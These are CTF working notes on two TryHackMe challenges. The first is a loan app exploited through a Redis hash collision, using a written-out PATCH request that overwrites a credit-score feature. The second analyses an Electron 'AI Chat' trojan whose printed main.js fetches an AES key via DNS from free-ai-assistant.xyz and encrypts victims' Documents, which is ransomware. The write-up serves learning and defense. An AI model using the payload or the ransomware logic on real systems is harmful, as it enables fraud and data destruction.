# Contextland CTF — Working Notes

**Status:** IN PROGRESS (user still adding screenshots)
**Date:** 2026-11-27
**Platform:** TryHackMe (flags prefixed THM{})

---

## Challenge 1: CortexLend — AI-Powered Lending (Feature Store Namespace Collision)

### Target
- IP: `10.49.175.247`
- Port 80: HTTP — nginx 1.24.0 (Ubuntu), title "CortexLend × AI-Powered Lending"
- Port 22: SSH — OpenSSH 9.6p1 Ubuntu

### Recon
**Nmap:** `nmap -sV -sC 10.49.175.247`
- Discovered exposed `.git` repo at `http://10.49.175.247/.git/`
- Last commit message: "Initial ML pipeline implementation"

**Git Dumper:**
```
git-dumper http://10.49.175.247/.git/ reconstructed-repo
```
Recovered files: `app.py`, `feature_store.py`, `pipeline_utils.py`, `templates/`

### Source Code Analysis

**pipeline_utils.py:**
- FNV32 hash function used to key all Redis fields
- `FEATURE_NAMES = ['credit_duii', 'months_employed', 'loan_default_flag', 'num_late_payments', 'debt_to_income']`
- Comment in code: `# collides with pref_yqtzeh - THE VULNERABILITY`
- `credit_duii` FNV32 hash == `pref_yqtzeh` FNV32 hash (hash collision)

**feature_store.py:**
- `store_preference(user_id, key, value)` → stores at `user:{user_id}:features` with hashed key
- `get_feature_vector(user_id)` → reads same hash for ML features
- **Root cause:** preferences and ML features share the SAME Redis hash, keyed by FNV32(field_name)

**app.py key logic:**
```python
# Loan approval: flag given only if score > 0.7
score = float(model.predict_proba([features])[0][1])
if score > 0.7:
    flag = open('/flag.txt').read().strip()

# PATCH /api/profile/preferences — no sanitization on key names
def update_preferences():
    for key, value in data.items():
        store_preference(session['user_id'], key, str(value))
```

**Debug endpoints (unauthenticated):**
- `/api/debug/features` — reveals feature names and storage schema
- `/api/debug/model` — reveals model type, key format `user:{uid}:features`
- `/api/debug/pipeline` — confirms unified feature store

### Vulnerability
**Hash Namespace Collision via PATCH /api/profile/preferences**

`fnv32('credit_duii') == fnv32('pref_yqtzeh')`

By PATCHing a preference named `pref_yqtzeh` with value `750`, the attacker overwrites
the `credit_duii` ML feature (credit score) in Redis, boosting the loan model score above 0.7.

### Exploit
```http
PATCH /api/profile/preferences HTTP/1.1
Host: 10.49.175.247
Content-Type: application/json
Cookie: session=<session_cookie>

{
  "pref_yqtzeh": "750",
  "notification_freq": "monthly",
  "theme": "gg",
  "timezone": "America/New_York"
}
```
Response: `{"fields":["pref_yqtzeh","notification_freq","theme","timezone"],"status":"updated"}`

Then POST to `/api/loan/apply` → score 99.6% → approved.

### Flag
```
THM{f34tur3_st0r3_n4m3sp4c3_c0ll1s10n}
```

---

## Challenge 2: Malware RE — Electron "AI Chat" Trojan

### Sample
- File: `app.asar` (Electron app archive)
- Found at: `~/Downloads/Users/developer/Downloads/app.asar`
- Presented as: "AI Chat" assistant app

### File Structure (from app.asar)
- `index.html` — chat UI
- `main.js` — MALICIOUS (Electron main process)
- `renderer.js` — fake AI chat responses (benign UI)
- `styles.css` — UI styling
- `package.json` — `{"name":"ai-chat","version":"1.0.0","main":"main.js"}`

### Malicious main.js Analysis
```javascript
const IV = Buffer.from('4b7a9c2e1f8d3a6b4b7a9c2e1f8d3a6b', 'hex')  // hardcoded IV
const FLAG_DOMAIN = 'free-ai-assistant.xyz'
const TARGET_DIR = path.join('C:', 'Users', 'developer', 'Documents')

// Step 1: Fetch AES key from DNS TXT record
function getKeyFromDNS(domain, callback) {
  dns.resolveTxt(domain, (err, records) => {
    const key = records.flat().join('')
    callback(key)
  })
}

// Step 2: Encrypt each file with AES-256-CBC
function encryptFile(inputPath, keyString) {
  const key = Buffer.from(keyString, 'hex').slice(0, 32)
  const cipher = crypto.createCipheriv('aes-256-cbc', key, IV)
  // writes .bin, deletes original
}

// Step 3: On window ready, encrypt all files in TARGET_DIR
getKeyFromDNS(FLAG_DOMAIN, (key) => {
  const files = fs.readdirSync(TARGET_DIR)
  files.forEach(file => encryptFile(filePath, key))
})
```

**Key observations:**
- DNS C2: encryption key delivered via TXT record of `free-ai-assistant.xyz`
- nodeIntegration: true + contextIsolation: false → full Node.js access from renderer
- Fixed IV reuse (cryptographic weakness)
- Drops .bin files, deletes originals (ransomware behaviour)

### Status: PENDING
- Still awaiting additional screenshots / flag for this challenge

---

## TODO (user still adding evidence)
- [ ] Challenge 2 flag / remaining steps
- [ ] Any additional challenges
- [ ] Screenshots: images 1, 2, 3, 5, 6, 7, 9 captured ✓; image 4 captured ✓; image 8 missing
